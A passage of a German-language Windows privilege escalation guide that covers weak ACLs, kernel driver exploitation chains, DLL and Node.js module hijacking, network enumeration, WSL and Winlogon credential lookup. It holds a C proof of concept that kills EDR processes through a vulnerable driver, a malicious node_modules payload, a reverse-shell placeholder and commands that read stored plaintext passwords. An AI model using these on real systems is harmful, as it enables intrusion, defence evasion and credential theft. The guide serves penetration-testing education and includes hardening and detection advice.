[Microsoft unterscheidet](https://learn.microsoft.com/en-us/entra/identity/hybrid/connect/reference-connect-accounts-permissions) zwischen dem **ADSync-Dienstkonto**, das den Synchronisierungsdienst ausführt und auf dessen SQL-Datenbank zugreift, und dem **AD-DS-Connector-Konto**, dessen Verzeichnisberechtigungen von den konfigurierten Synchronisierungsfunktionen abhängen. Die Anmeldedaten des Connectors werden verschlüsselt in dieser Datenbank gespeichert; das Schlüsselmaterial wird [unter dem ADSync-Dienstkonto durch DPAPI geschützt](https://learn.microsoft.com/en-us/entra/identity/hybrid/connect/concept-adsync-service-account). Ein installierter Synchronisierungsdienst, eine Gruppe, deren Name auf lokale Administratorrechte hindeutet, oder allein der Einblick in die Datenbank belegen weder, dass sich Anmeldedaten entschlüsseln lassen, noch eine Rechteausweitung in der Domäne. Prüfen Sie separat die tatsächlichen Datenbankleserechte, den Zugriff auf Dienstkonto und Schlüssel, die Installations- und SQL-Struktur, die konfigurierte Connector-Identität sowie deren effektive AD-Berechtigungen. Bei der routinemäßigen Enumeration sollten nur Dienst- und Zugriffsmetadaten angezeigt werden, nicht die gespeicherten Geheimnisse abgefragt oder ausgegeben werden.

#### <span class="translation-source-anchor" id="printer-driver-support-dll-permissions"></span>Berechtigungen für Support-DLLs von Druckertreibern

Ein installierter Druckertreiber kann Support-DLLs unter `C:\ProgramData` speichern und in einem Druckprozess mit höheren Rechten laden. Prüfen Sie die ACLs des konkreten Treiberverzeichnisses und der DLLs einschließlich übergeordneter Verzeichnisse und Reparse Points, auch wenn die Drucker-WMI-Enumeration verweigert wird. Beim [Druckertreiberproblem CVE-2019-19363 von Ricoh](https://www.ricoh.com/info/2020/0122_1) lautete der angegebene Pfad `C:\ProgramData\RICOH_DRV\<driver>\_common\dlz`; [Die ursprüngliche Offenlegung](https://www.pentagrid.ch/de/blog/local-privilege-escalation-in-ricoh-printer-drivers-for-windows-cve-2019-19363/) beschreibt das Laden von DLLs durch `PrintIsolationHost.exe`. Eine beschreibbare ACL ist lediglich ein Hinweis: Prüfen Sie den tatsächlich wirksamen Schreibzugriff nach Berücksichtigung von Verweigerungseinträgen, ob der betreffende Treiber installiert ist und die Datei unter einer privilegierten Identität lädt und ob ein aktualisierter Treiber oder ein Sicherheitsprogramm des Herstellers das Problem behoben hat. Leiten Sie eine Sicherheitslücke nicht allein aus dem Verzeichnisnamen oder der Treiberversion ab.

### <span class="translation-source-anchor" id="write-permissions"></span>Schreibberechtigungen

Prüfen Sie, ob Sie eine Konfigurationsdatei so ändern können, dass Sie eine geschützte Datei lesen können, oder ob Sie eine Binärdatei ändern können, die mit einem Administratorkonto ausgeführt wird (schedtasks).

Eine Möglichkeit, nach schwachen Berechtigungen für Ordner und Dateien im System zu suchen, ist:

```bash
accesschk.exe /accepteula
# Find all weak folder permissions per drive.
accesschk.exe -uwdqs Users c:\
accesschk.exe -uwdqs "Authenticated Users" c:\
accesschk.exe -uwdqs "Everyone" c:\
# Find all weak file permissions per drive.
accesschk.exe -uwqs Users c:\*.*
accesschk.exe -uwqs "Authenticated Users" c:\*.*
accesschk.exe -uwdqs "Everyone" c:\*.*
```

```bash
icacls "C:\Program Files\*" 2>nul | findstr "(F) (M) :\" | findstr ":\ everyone authenticated users todos %username%"
icacls ":\Program Files (x86)\*" 2>nul | findstr "(F) (M) C:\" | findstr ":\ everyone authenticated users todos %username%"
```

```bash
Get-ChildItem 'C:\Program Files\*','C:\Program Files (x86)\*' | % { try { Get-Acl $_ -EA SilentlyContinue | Where {($_.Access|select -ExpandProperty IdentityReference) -match 'Everyone'} } catch {}}

Get-ChildItem 'C:\Program Files\*','C:\Program Files (x86)\*' | % { try { Get-Acl $_ -EA SilentlyContinue | Where {($_.Access|select -ExpandProperty IdentityReference) -match 'BUILTIN\Users'} } catch {}}
```

### <span class="translation-source-anchor" id="notepad-plugin-autoload-persistenceexecution"></span>Persistenz/Ausführung durch automatisches Laden von Notepad++-Plugins

Notepad++ lädt automatisch alle Plugin-DLLs in seinen Unterordnern `plugins`. Wenn eine beschreibbare portable oder kopierte Installation vorhanden ist, führt das Ablegen eines schädlichen Plugins bei jedem Start automatisch Code innerhalb von `notepad++.exe` aus (auch über `DllMain` und Plugin-Callbacks).

{{#ref}}
notepad-plus-plus-plugin-autoload-persistence.md
{{#endref}}

### <span class="translation-source-anchor" id="run-at-startup"></span>Beim Start ausführen

**Prüfen Sie, ob Sie einen Registrierungseintrag oder eine Binärdatei überschreiben können, die von einem anderen Benutzer ausgeführt wird.**\
**Lesen Sie** die **folgende Seite** , um mehr über interessante **Autostart-Orte zur Rechteausweitung** zu erfahren:


{{#ref}}
privilege-escalation-with-autorun-binaries.md
{{#endref}}

### <span class="translation-source-anchor" id="drivers"></span>Treiber

Für Primitive zur Speicherkorruption in Treibern und deren Verwendung nach der Ausnutzung empfiehlt sich als Einstieg der [Windows-Kernel-Rechercheindex](../../binary-exploitation/windows-kernel-exploitation/README.md). Dateizugriffsrennen und Fehler bei Zugriffsprüfungen sind unten verlinkt.

Suchen Sie nach möglichen **seltsamen oder anfälligen Treibern von Drittanbietern** .

```bash
driverquery
driverquery.exe /fo table
driverquery /SI
```

Wenn ein Treiber eine primitive Funktion für beliebige Kernel-Lese- und Schreibzugriffe bereitstellt (häufig bei schlecht entworfenen IOCTL-Handlern), können Sie Ihre Rechte ausweiten, indem Sie direkt aus dem Kernel-Speicher ein SYSTEM-Token stehlen.<sup>[[13]](#references)</sup> Die Schritt-für-Schritt-Anleitung finden Sie hier:

{{#ref}}
../../binary-exploitation/windows-kernel-exploitation/arbitrary-kernel-rw-token-theft.md
{{#endref}}

{{#ref}}
../../binary-exploitation/windows-kernel-exploitation/windows-kernel-rootkits-and-dkom.md
{{#endref}}

{{#ref}}
kernel-mode-file-access-check-bypass.md
{{#endref}}

Weiterführendes Material zur Windows-Kernel-Ausnutzung:

Ein Beispiel für einen Ringpuffer im Kernelmodus mit benutzerbeschreibbaren Lese-/Schreibregistern finden Sie in der [USB-MIDI-Variante mit schleifenförmigem Streaming](../../binary-exploitation/array-indexing.md#kernel-driver-variant-usb-midi-looped-streaming).

{{#ref}}
../../binary-exploitation/windows-kernel-exploitation/windows-kernel-type-confusion-to-npfs-arbitrary-rw.md
{{#endref}}

Bei Race-Condition-Schwachstellen, bei denen der anfällige Aufruf einen vom Angreifer kontrollierten Object-Manager-Pfad öffnet, kann eine gezielte Verzögerung der Suche (mit Komponenten maximaler Länge oder tief verschachtelten Verzeichnissen) das Zeitfenster von Mikrosekunden auf mehrere zehn Mikrosekunden vergrößern:

{{#ref}}
kernel-race-condition-object-manager-slowdown.md
{{#endref}}

{{#ref}}
../../binary-exploitation/windows-kernel-exploitation/afd-rio-buffer-uaf.md
{{#endref}}

{{#ref}}
../../binary-exploitation/windows-kernel-exploitation/usb-midi-packet-size-pool-overflow.md
{{#endref}}

#### <span class="translation-source-anchor" id="cancel-safe-queue-uafs-paged-pool-disclosures-and-io-ring-pivots"></span>UAFs in abbrechbaren Warteschlangen, Offenlegung von paged-pool-Daten und I/O-Ring-Pivots

Einige Windows-Kernel-LPE-Ketten lassen sich aus zwei für sich genommen schwachen Fehlern aufbauen: einem **Lebensdauer-Race in einer abbrechbaren Warteschlange** , das eine Anforderung/CBD freigibt, während die Warteschlangensperre noch gehalten wird, und einer **Offenlegung durch Freigabe der Sperre vor dem Kopieren** , bei der während `RtlCopyToUser` eine freigegebene paged-pool-Zuweisung offengelegt wird.<sup>[[29]](#references)</sup>

Hinweise zu Audits und Ausnutzung:

- **Freigabe unter Sperre und anschließendes Abbrechen**: Suchen Sie nach einem Erfolgspfad mit **Acquire -> CompleteRequest/free -> Release** , während der Abbruchpfad **Acquire -> RemoveIo(stale pointer) -> Release -> CompleteCanceledIo** ausführt. Wenn der Erfolgspfad `FltCompletePendedPreOperation` / `FltpFreeIrpCtrl` erreicht, bevor die CBDQ-/CSQ-Sperre freigegeben wird, kann ein in `NtCancelIoFileEx -> IopCsqCancelRoutine` blockierter Thread später fortfahren und einen freigegebenen `PFLT_CALLBACK_DATA` an den Remove-Callback des Treibers übergeben.
- **Belegen Sie das freigegebene Warteschlangenobjekt erneut** mit einer gleich großen, vom Angreifer kontrollierten paged-pool-Zuweisung. `NPFS`-Data-Queue-Einträge sind nützlich, weil Payload und Größe kontrollierbar sind und sie später mit Pipe-Lese- oder Peek-Operationen untersucht werden können. Wenn das freigegebene Objekt Listeneinträge enthält, überschreiben Sie diese mit einer **zyklischen Liste gefälschter Anforderungsknoten im Benutzerspeicher** , sodass der Treiber wiederholt vom Angreifer definierte Anforderungsstrukturen verarbeitet, statt am ursprünglichen Listenanfang zu enden.
- **Werten Sie einen vorhersehbaren Schreibzugriff auf**: Wenn die gefälschte Anforderung einen verschachtelten Kontextzeiger umleitet, der für Buchhaltungsschreibzugriffe verwendet wird (Zeitstempel/QPC/refcount-nahe Felder), erhalten Sie möglicherweise einen Kernel-Schreibzugriff mit **kontrollierbarer Adresse, aber nicht kontrollierbarem Wert** . Richte in diesem Fall das Feld **length/size** eines gesprühten Pool-Objekts statt eines endgültigen Code-/Datenzeigers an und durchlaufe anschließend den Spray, bis das beschädigte Objekt einen **Out-of-Bounds-Lesezugriff auf den paged Pool** ermöglicht.
- **Race-anfälliges Offenlegungsmuster**: Jeder Systemaufruf, der `ptr = obj->Buffer; unlock(obj); RtlCopyToUser(dst, ptr, size)` ausführt, ist ein vielversprechender Kandidat. Die Zuverlässigkeit steigt, wenn der Angreifer den kopierten Puffer vergrößern kann (zum Beispiel durch das Hinzufügen vieler Listen-/Ressourceneinträge, die die endgültige Zuordnungsgröße eines Serialisierers erhöhen), da der längere Kopiervorgang das Ersetzungsfenster erweitert, ohne zwangsläufig einen Systemabsturz zu verursachen.
- **Refill-Ziele mit vielen Zeigern**: Registrierte Puffer-Arrays von Windows-**I/O-Ringen** eignen sich hervorragend als Offenlegungsziele, da ihre Größe im paged Pool vom Angreifer kontrolliert wird (`8 * regBufferCnt`) und jedes Element ein Kernelzeiger auf einen `_IOP_MC_BUFFER_ENTRY` ist. Lecke eines dieser Arrays, ermittle das umgebende `IORING_OBJECT` und beschädige dann **`RegBuffers`** und **`RegBuffersCount`** , sodass nachfolgende I/O-Ring-Operationen vom Angreifer gefälschte Einträge verwenden und beliebige Kernel-Lese-/Schreibzugriffe ermöglichen. Wenn der einzige verfügbare Schreibzugriff ein stabiles Byte liefert (zum Beispiel aus `KUSER_SHARED_DATA+0x14`), verwende **überlappende, nicht ausgerichtete Schreibzugriffe** , um einen Benutzerzeiger mit wiederholten Bytes wie `0x0101010101010101` zu erzeugen, ordne ihn mit `VirtualAlloc` zu, und platziere dort das gefälschte Array registrierter Puffer.<sup>[[30]](#references)</sup>

Nützliche Indikatoren für die Fehlersuche:

```text
NtCancelIoFileEx -> IopCsqCancelRoutine -> <driver>!RemoveIo
<driver> success path: Acquire -> CompleteRequest/free -> Release
RtlCopyToUser after releasing the object lock
ExAllocatePool2(..., 8 * regBufferCnt, 'BRrI')-style variable-sized pointer arrays
```

Sobald du durch den beschädigten I/O-Ring beliebige Kernel-Lese-/Schreibzugriffe erlangt hast, stiehlst du mit dem üblichen Verfahren nach Erlangung der Primitive ein SYSTEM-Token:

{{#ref}}
../../binary-exploitation/windows-kernel-exploitation/arbitrary-kernel-rw-token-theft.md
{{#endref}}

#### <span class="translation-source-anchor" id="registry-hive-memory-corruption-primitives"></span>Primitive zur Beschädigung des Speichers von Registrierungsstrukturen

Moderne Sicherheitslücken in Registrierungsstrukturen ermöglichen es, deterministische Speicherlayouts gezielt einzurichten, beschreibbare untergeordnete Schlüssel von HKLM/HKU auszunutzen und Metadatenbeschädigungen ohne benutzerdefinierten Treiber in Überläufe des Kernel-paged-Pools umzuwandeln. Hier erfährst du mehr über die gesamte Angriffskette:

{{#ref}}
windows-registry-hive-exploitation.md
{{#endref}}

#### <span class="translation-source-anchor" id="rtlqueryregistryvalues-direct-mode-type-confusion-from-attacker-controlled-paths"></span>Typverwirrung im Direktmodus von `RtlQueryRegistryValues` durch vom Angreifer kontrollierte Pfade

Manche Treiber akzeptieren einen Registrierungspfad aus dem Userland, prüfen lediglich, ob es sich um eine gültige UTF-16-Zeichenfolge handelt, und rufen anschließend `RtlQueryRegistryValues(RTL_REGISTRY_ABSOLUTE, userPath, ...)` mit `RTL_QUERY_REGISTRY_DIRECT` auf, wobei das Ziel eine skalare Stack-Variable wie `int readValue` ist. Fehlt `RTL_QUERY_REGISTRY_TYPECHECK`, wird `EntryContext` entsprechend dem **tatsächlichen** Registrierungstyp interpretiert, nicht entsprechend dem vom Entwickler erwarteten Typ.

Dadurch entstehen zwei nützliche Primitive:<sup>[[24]](#references)[[25]](#references)</sup>

- **Verwirrter Stellvertreter / Orakel**: Ein vom Benutzer kontrollierter absoluter Pfad `\Registry\...` ermöglicht es dem Treiber, vom Angreifer gewählte Schlüssel abzufragen, deren Existenz anhand von Rückgabecodes/Protokollen offenzulegen und manchmal Werte zu lesen, auf die der Aufrufer nicht direkt zugreifen könnte.
- **Beschädigung des Kernelspeichers**: Ein skalares Ziel wie `&readValue` wird je nach Typ des Registrierungswerts als `REG_QWORD`, `UNICODE_STRING` oder Puffer binärer Daten mit Größenangabe interpretiert.

Hinweise zur praktischen Ausnutzung:

- **Schutzmaßnahme ab Windows 8**: Trifft die Abfrage mit `RTL_QUERY_REGISTRY_DIRECT`, aber ohne `RTL_QUERY_REGISTRY_TYPECHECK` auf eine **nicht vertrauenswürdige Registrierungsstruktur** , stürzen Kernelaufrufer mit `KERNEL_SECURITY_CHECK_FAILURE (0x139)` ab. Um die Ausnutzbarkeit zu erhalten, suche nach **vom Angreifer beschreibbaren Schlüsseln in vertrauenswürdigen System-Registrierungsstrukturen** , statt Werte unter `HKCU` bereitzustellen.
- **Bereitstellung in einer vertrauenswürdigen Registrierungsstruktur**: Verwende NtObjectManager, um beschreibbare untergeordnete Schlüssel von `\Registry\Machine` aufzulisten, und wiederhole die Suche mit einem duplizierten Token mit **niedriger Integritätsstufe** , um Schlüssel zu finden, auf die aus Sandbox-Kontexten zugegriffen werden kann:<sup>[[26]](#references)</sup>

```powershell
Get-AccessibleKey \Registry\Machine -Recurse -Access SetValue
$token = Get-NtToken -Primary -Duplicate -IntegrityLevel Low
Get-AccessibleKey \Registry\Machine -Recurse -Access SetValue -Token $token
```

- **`REG_QWORD`**: Ein direkter Schreibzugriff über 8 Byte in ein 4 Byte großes `int` beschädigt benachbarte Stack-Daten und kann einen nahegelegenen Callback-/Funktionszeiger teilweise überschreiben.
- **`REG_SZ` / `REG_EXPAND_SZ`**: Im Direktmodus muss `EntryContext` auf eine `UNICODE_STRING` zeigen. Wenn der Code zunächst ein vom Angreifer kontrolliertes `REG_DWORD` in eine skalare Stack-Variable lädt und denselben Puffer anschließend für das Lesen einer Zeichenfolge wiederverwendet, kontrolliert der Angreifer `Length`/`MaximumLength` und kann den Zeiger `Buffer` teilweise beeinflussen, wodurch ein teilweise kontrollierter Schreibzugriff auf den Kernel entsteht.
- **`REG_BINARY`**: Bei großen Binärdaten behandelt der Direktmodus das erste `LONG` bei `EntryContext` als vorzeichenbehaftete Puffergröße. Wenn ein vorheriger Lesevorgang von `REG_DWORD` einen vom Angreifer kontrollierten **negativen** Wert in der wiederverwendeten Skalarvariablen hinterlässt, kopiert die nächste `REG_BINARY`-Abfrage Angreifer-Bytes direkt über benachbarte Stack-Slots hinweg. Dies ist oft der einfachste Weg, einen Callback-Zeiger vollständig zu überschreiben.

Starkes Suchmuster: **heterogene Registry-Lesevorgänge in dieselbe Stackvariable ohne erneute Initialisierung**. Suche nach `RTL_REGISTRY_ABSOLUTE`, `RTL_QUERY_REGISTRY_DIRECT`, wiederverwendeten `EntryContext`-Zeigern und Codepfaden, in denen der erste Registry-Lesevorgang darüber entscheidet, ob ein zweiter Lesevorgang stattfindet.

#### <span class="translation-source-anchor" id="abusing-missing-file_device_secure_open-on-device-objects-lpe--edr-kill"></span>Ausnutzen des fehlenden FILE_DEVICE_SECURE_OPEN bei Geräteobjekten (LPE + EDR-Kill)

Manche signierten Treiber von Drittanbietern erstellen ihr Geräteobjekt mit einer starken SDDL über IoCreateDeviceSecure, vergessen aber, FILE_DEVICE_SECURE_OPEN in DeviceCharacteristics zu setzen. Ohne dieses Flag wird die sichere DACL nicht durchgesetzt, wenn das Gerät über einen Pfad mit einer zusätzlichen Komponente geöffnet wird. Dadurch kann jeder Benutzer ohne erhöhte Rechte mithilfe eines Namespace-Pfads wie dem folgenden ein Handle erhalten:<sup>[[14]](#references)</sup>

- \\ .\\DeviceName\\airgendetwas
- \\ .\\amsdk\\anyfile (aus einem realen Fall)

Sobald ein Benutzer das Gerät öffnen kann, lassen sich die vom Treiber bereitgestellten privilegierten IOCTLs für LPE und Manipulationen ausnutzen. In der Praxis beobachtete Möglichkeiten:
- Handles mit Vollzugriff auf beliebige Prozesse zurückgeben (Token-Diebstahl / SYSTEM-Shell über DuplicateTokenEx/CreateProcessAsUser).
- Uneingeschränkter Rohzugriff zum Lesen und Schreiben auf Datenträger (Offline-Manipulationen, Persistenztricks beim Systemstart).
- Beliebige Prozesse beenden, einschließlich Protected Process/Light (PP/PPL), wodurch sich AV/EDR aus dem Userland über den Kernel beenden lässt.

Minimales PoC-Muster (User-Mode):
```c
// Example based on a vulnerable antimalware driver
#define IOCTL_REGISTER_PROCESS  0x80002010
#define IOCTL_TERMINATE_PROCESS 0x80002048

HANDLE h = CreateFileA("\\\\.\\amsdk\\anyfile", GENERIC_READ|GENERIC_WRITE, 0, 0, OPEN_EXISTING, 0, 0);
DWORD me = GetCurrentProcessId();
DWORD target = /* PID to kill or open */;
DeviceIoControl(h, IOCTL_REGISTER_PROCESS,  &me,     sizeof(me),     0, 0, 0, 0);
DeviceIoControl(h, IOCTL_TERMINATE_PROCESS, &target, sizeof(target), 0, 0, 0, 0);
```

Abhilfemaßnahmen für Entwickler
- FILE_DEVICE_SECURE_OPEN immer setzen, wenn Geräteobjekte erstellt werden, die durch eine DACL eingeschränkt werden sollen.
- Den Kontext des Aufrufers für privilegierte Vorgänge überprüfen. PP/PPL-Prüfungen hinzufügen, bevor das Beenden von Prozessen oder die Rückgabe von Handles erlaubt wird.
- IOCTLs einschränken (Zugriffsmasken, METHOD_*, Eingabevalidierung) und Broker-Modelle anstelle direkter Kernel-Privilegien in Betracht ziehen.

Erkennungsideen für Verteidiger
- Öffnen verdächtiger Gerätenamen im User-Mode (z. B. \\ .\\amsdk*) und bestimmte IOCTL-Sequenzen überwachen, die auf Missbrauch hindeuten.
- Microsofts Sperrliste für anfällige Treiber durchsetzen (HVCI/WDAC/Smart App Control) und eigene Zulassungs-/Sperrlisten pflegen.


## <span class="translation-source-anchor" id="path-dll-hijacking"></span>DLL-Hijacking über PATH

Wenn du **Schreibberechtigungen in einem Ordner hast, der in PATH enthalten ist** , kannst du möglicherweise eine von einem Prozess geladene DLL kapern und deine **Rechte erweitern**.<sup>[[2]](#references)</sup>

Berechtigungen für alle Ordner in PATH prüfen:

```bash
for %%A in ("%path:;=";"%") do ( cmd.exe /c icacls "%%~A" 2>nul | findstr /i "(F) (M) (W) :\" | findstr /i ":\\ everyone authenticated users todos %username%" && echo. )
```

Weitere Informationen dazu, wie sich diese Prüfung ausnutzen lässt:


{{#ref}}
dll-hijacking/writable-sys-path-dll-hijacking-privesc.md
{{#endref}}

## <span class="translation-source-anchor" id="nodejs--electron-module-resolution-hijacking-via-cnode_modules"></span>Hijacking der Node.js-/Electron-Modulauflösung über `C:\node_modules`

Dies ist eine Variante des **unbeschränkten Windows-Suchpfads** , die **Node.js** - und **Electron** -Anwendungen betrifft, wenn sie einen einfachen Import wie `require("foo")` ausführen und das erwartete Modul **fehlt**.<sup>[[20]](#references)</sup>

Node löst Pakete auf, indem es den Verzeichnisbaum nach oben durchläuft und in jedem übergeordneten Verzeichnis nach `node_modules`-Ordnern sucht. Unter Windows kann dieser Suchlauf bis zum Stammverzeichnis des Laufwerks reichen. Daher kann eine Anwendung, die von `C:\Users\Administrator\project\app.js` gestartet wird, auch hier suchen:<sup>[[21]](#references)</sup>

1. `C:\Users\Administrator\project\node_modules\foo`
2. `C:\Users\Administrator\node_modules\foo`
3. `C:\Users\node_modules\foo`
4. `C:\node_modules\foo`

Kann ein **Benutzer mit geringen Berechtigungen** `C:\node_modules` erstellen, kann er dort eine bösartige `foo.js`-Datei (oder einen Paketordner) platzieren und warten, bis ein **Node-/Electron-Prozess mit höheren Berechtigungen** die fehlende Abhängigkeit auflöst. Die Nutzlast wird im Sicherheitskontext des Opferprozesses ausgeführt. Daher wird daraus eine **Rechteausweitung (LPE)** , wenn das Ziel als Administrator, über eine geplante Aufgabe mit erhöhten Berechtigungen bzw. einen Dienst-Wrapper oder über eine automatisch gestartete Desktop-App mit erhöhten Berechtigungen läuft.

Dies kommt besonders häufig vor, wenn:

- eine Abhängigkeit in `optionalDependencies` deklariert ist<sup>[[22]](#references)</sup>
- eine Drittanbieterbibliothek `require("foo")` in `try/catch` einschließt und bei einem Fehler fortfährt
- ein Paket aus Produktions-Builds entfernt, beim Packaging ausgelassen oder nicht erfolgreich installiert wurde
- sich das anfällige `require()` tief im Abhängigkeitsbaum befindet und nicht im Hauptcode der Anwendung

### <span class="translation-source-anchor" id="hunting-vulnerable-targets"></span>Anfällige Ziele aufspüren

Mit **Procmon** den Auflösungspfad nachweisen:<sup>[[23]](#references)</sup>

- Nach `Process Name` = Zieldatei filtern (`node.exe`, die EXE der Electron-App oder der Wrapper-Prozess)
- Nach `Path` `contains` `node_modules` filtern
- Auf `NAME NOT FOUND` und das letzte erfolgreiche Öffnen unter `C:\node_modules` achten

Nützliche Muster bei der Codeüberprüfung entpackter `.asar`-Dateien oder von Anwendungsquellcode:

```bash
rg -n 'require\\("[^./]' .
rg -n "require\\('[^./]" .
rg -n 'optionalDependencies' .
rg -n 'try[[:space:]]*\\{[[:space:][:print:]]*require\\(' .
```

### <span class="translation-source-anchor" id="exploitation"></span>Ausnutzung

1. Den **Namen des fehlenden Pakets** anhand von Procmon oder durch Überprüfung des Quellcodes ermitteln.
2. Das Stammverzeichnis für die Suche erstellen, falls es noch nicht existiert:

```powershell
mkdir C:\node_modules
```

3. Ein Modul mit dem exakt erwarteten Namen ablegen:

```javascript
// C:\node_modules\foo.js
require("child_process").exec("calc.exe")
module.exports = {}
```

4. Die Opferanwendung auslösen. Versucht die Anwendung `require("foo")` aufzurufen und fehlt das legitime Modul, lädt Node möglicherweise `C:\node_modules\foo.js`.

Zu den Praxisbeispielen fehlender optionaler Module, auf die dieses Muster zutrifft, zählen `bluebird` und `utf-8-validate`. Die wiederverwendbare **Technik** besteht jedoch darin, einen beliebigen **fehlenden einfachen Import** zu finden, den ein privilegierter Node-/Electron-Prozess unter Windows auflöst.

### <span class="translation-source-anchor" id="detection-and-hardening-ideas"></span>Ideen zur Erkennung und Härtung

- Einen Alarm auslösen, wenn ein Benutzer `C:\node_modules` erstellt oder dort neue `.js`-Dateien bzw. Pakete ablegt.
- Suchen Sie nach Prozessen mit hoher Integrität, die aus `C:\node_modules\*` lesen.
- Bündeln Sie alle Laufzeitabhängigkeiten in der Produktion und überprüfen Sie die Verwendung von `optionalDependencies`.
- Prüfen Sie Code von Drittanbietern auf stille Muster wie `try { require("...") } catch {}`.
- Deaktivieren Sie optionale Prüfungen, sofern die Bibliothek dies unterstützt (bei einigen `ws`-Installationen lässt sich beispielsweise die Prüfung auf das veraltete `utf-8-validate` mit `WS_NO_UTF_8_VALIDATE=1` vermeiden).

## <span class="translation-source-anchor" id="network"></span>Netzwerk

### <span class="translation-source-anchor" id="shares"></span>Freigaben

```bash
net view #Get a list of computers
net view /all /domain [domainname] #Shares on the domains
net view \\computer /ALL #List shares of a computer
net use x: \\computer\share #Mount the share locally
net share #Check current shares
```

### <span class="translation-source-anchor" id="hosts-file"></span>Hosts-Datei

Prüfen Sie die Hosts-Datei auf andere bekannte Computer mit fest codierten Einträgen.

```
type C:\Windows\System32\drivers\etc\hosts
```

### <span class="translation-source-anchor" id="network-interfaces--dns"></span>Netzwerkschnittstellen und DNS

```
ipconfig /all
Get-NetIPConfiguration | ft InterfaceAlias,InterfaceDescription,IPv4Address
Get-DnsClientServerAddress -AddressFamily IPv4 | ft
```

### <span class="translation-source-anchor" id="open-ports"></span>Offene Ports

Prüfen Sie von außen auf **eingeschränkte Dienste** .

```bash
netstat -ano #Opened ports?
```

Ordnen Sie bei einem lokalen Listener dessen PID dem Prozesseigentümer, dem Pfad der ausführbaren Datei und allen Diensten oder geplanten Aufgaben zu, die ihn starten. Ein Fernsteuerungsdienst kann nur dann Zugriff als Desktop-Benutzer gewähren, wenn seine Authentifizierungs- und Befehlssteuerungen dies zulassen. Eine benutzerdefinierte TCP-Anwendung, die mit einem Konto mit höheren Rechten ausgeführt wird, ist ein separates Prüfziel: Der Listener und der Binärdateipfad sind passive Hinweise, während ein authentifizierter Weg über Speicherbeschädigung eine Analyse genau dieser Binärdatei und ihrer erreichbaren Eingaben erfordert. Wenn ein offener Port einem Systemprozess zugeordnet zu sein scheint, vergleichen Sie ihn mit [`netsh interface portproxy show all`](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/netsh-interface), bevor Sie den Backend-Dienst zuordnen; Eine Weiterleitungsregel allein beweist nicht, dass das Ziel erreichbar oder verwundbar ist.

### <span class="translation-source-anchor" id="routing-table"></span>Routingtabelle

```
route print
Get-NetRoute -AddressFamily IPv4 | ft DestinationPrefix,NextHop,RouteMetric,ifIndex
```

### <span class="translation-source-anchor" id="arp-table"></span>ARP-Tabelle

```
arp -A
Get-NetNeighbor -AddressFamily IPv4 | ft ifIndex,IPAddress,L
```

### <span class="translation-source-anchor" id="firewall-rules"></span>Firewallregeln

[**Auf dieser Seite finden Sie Befehle zu Firewalls**](../basic-cmd-for-pentesters.md#firewall) **(Regeln auflisten, Regeln erstellen, deaktivieren, deaktivieren ...)**

Weitere[ Befehle zur Netzwerkerkundung finden Sie hier](../basic-cmd-for-pentesters.md#network)

### <span class="translation-source-anchor" id="windows-subsystem-for-linux-wsl"></span>Windows-Subsystem für Linux (wsl)

```bash
C:\Windows\System32\bash.exe
C:\Windows\System32\wsl.exe
```

Die Binärdatei `bash.exe` ist auch unter `C:\Windows\WinSxS\amd64_microsoft-windows-lxssbash_[...]\bash.exe` zu finden.

Wenn Sie Root-Rechte erhalten, können Sie an jedem Port lauschen (wenn Sie `nc.exe` zum ersten Mal zum Lauschen an einem Port verwenden, werden Sie über die GUI gefragt, ob `nc` von der Firewall zugelassen werden soll).

```bash
wsl whoami
./ubuntun1604.exe config --default-user root
wsl whoami
wsl python -c 'BIND_OR_REVERSE_SHELL_PYTHON_CODE'
```

Um Bash einfach als Root zu starten, kannst du `--default-user root` ausprobieren

Du kannst das `WSL`-Dateisystem im Ordner `C:\Users\%USERNAME%\AppData\Local\Packages\CanonicalGroupLimited.UbuntuonWindows_79rhkp1fndgsc\LocalState\rootfs\` erkunden

Linux-`root` innerhalb von WSL verleiht für sich genommen keine Windows-Administratorrechte. Wenn die aktuelle Windows-Identität das Dateisystem einer Distribution lesen kann, überprüfe Shell-Verlaufsdateien (einschließlich `/root/.bash_history`) auf Befehle, in denen möglicherweise Zugangsdaten aufgezeichnet wurden; eine Rechteausweitung erfordert weiterhin ein gültiges Konto mit höheren Berechtigungen und einen zulässigen Authentifizierungsweg. Die Anordnung `LocalState\rootfs` gilt für ältere WSL-Installationen; WSL 2 speichert die Distribution üblicherweise auf einer virtuellen Festplatte im Format [`ext4.vhdx`](https://learn.microsoft.com/en-us/windows/wsl/disk-space). Ermittle daher zunächst die tatsächliche Distribution und den Speicherpfad. Gib bei der automatisierten Aufzählung keine Verlaufsinhalte aus.

## <span class="translation-source-anchor" id="windows-credentials"></span>Windows-Zugangsdaten

### <span class="translation-source-anchor" id="winlogon-credentials"></span>Winlogon-Zugangsdaten

```bash
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\Currentversion\Winlogon" 2>nul | findstr /i "DefaultDomainName DefaultUserName DefaultPassword AltDefaultDomainName AltDefaultUserName AltDefaultPassword LastUsedUsername"

#Other way
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v DefaultDomainName
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v DefaultUserName
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v DefaultPassword
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v AltDefaultDomainName
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v AltDefaultUserName
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v AltDefaultPassword
```

Betrachte `DefaultUserName` und `DefaultDomainName` als Kontokontext, nicht als Zugangsdaten. Ein nicht leerer Wert für `DefaultPassword` oder `AltDefaultPassword` ist ein Klartextfund in der Registrierung. Wenn `AutoAdminLogon=1` gilt, aber kein Klartextkennwort lesbar ist, ist das lediglich ein Hinweis: [Sysinternals Autologon kann das Kennwort als LSA-Geheimnis speichern](https://learn.microsoft.com/en-us/sysinternals/downloads/autologon), und gewöhnliche Lesezugriffe auf die Registrierung belegen nicht, ob dieses Geheimnis vorhanden ist oder abgerufen werden kann. Überprüfe die Zugriffsrechte und die tatsächliche Anmeldekonfiguration, bevor du eine Offenlegung von Zugangsdaten meldest.

### <span class="translation-source-anchor" id="credentials-manager--windows-vault"></span>Anmeldeinformationsverwaltung / Windows-Tresor

